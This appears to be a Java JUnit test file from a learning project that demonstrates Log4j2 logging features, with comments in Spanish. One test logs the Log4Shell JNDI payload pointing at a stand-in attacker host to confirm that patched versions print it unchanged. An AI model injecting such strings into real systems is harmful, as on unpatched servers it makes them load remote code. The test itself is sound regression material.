package dev.raul.oskar.learning.java.logging.log4j2;

import static org.assertj.core.api.Assertions.assertThat;

import org.apache.logging.log4j.LogManager;
import org.apache.logging.log4j.Logger;
import org.apache.logging.log4j.MarkerManager;
import org.apache.logging.log4j.ThreadContext;
import org.junit.jupiter.api.Test;

class Log4j2Test {

    @Test
    void parameterizedMessagesAndLambdas() {
        Memory memory = Memory.attach("l4t1", "%-5level %msg");
        Logger log = LogManager.getLogger("l4t1");
        log.info("pedido {} de {}", 42, "ana");
        log.debug("total: {}", () -> "calculado solo si DEBUG está activo");
        assertThat(memory.lines).containsExactly("INFO  pedido 42 de ana", "DEBUG total: calculado solo si DEBUG está activo");
    }

    @Test
    void threadContextIsLog4jsMdc() {
        Memory memory = Memory.attach("l4t2", "[%X{correlationId}] %msg");
        ThreadContext.put("correlationId", "req-3");
        try {
            LogManager.getLogger("l4t2").info("cobro");
        } finally {
            ThreadContext.clearAll();
        }
        assertThat(memory.lines).containsExactly("[req-3] cobro");
    }

    @Test
    void messagesNoLongerRunLookupsAfterLog4Shell() {
        Memory memory = Memory.attach("l4t3", "%msg");
        LogManager.getLogger("l4t3").info("usuario: {}", "${jndi:ldap://atacante.example/x}");
        LogManager.getLogger("l4t3").info("versión: ${java:version}");
        // Desde 2.17 los mensajes se registran tal cual: antes, ${jndi:...} hacía una consulta JNDI (CVE-2021-44228)
        assertThat(memory.lines).containsExactly("usuario: ${jndi:ldap://atacante.example/x}", "versión: ${java:version}");
    }

    @Test
    void lookupsStillWorkInTheConfigurationPattern() {
        Memory memory = Memory.attach("l4t4", "${java:version} | %msg");
        LogManager.getLogger("l4t4").info("hola");
        assertThat(memory.lines.getFirst()).startsWith("Java version ").endsWith("| hola"); // en la configuración, sí
    }

    @Test
    void markersTagEvents() {
        Memory memory = Memory.attach("l4t5", "%marker %msg");
        LogManager.getLogger("l4t5").warn(MarkerManager.getMarker("AUDITORIA"), "cambio de precio");
        assertThat(memory.lines).containsExactly("AUDITORIA cambio de precio");
    }
}
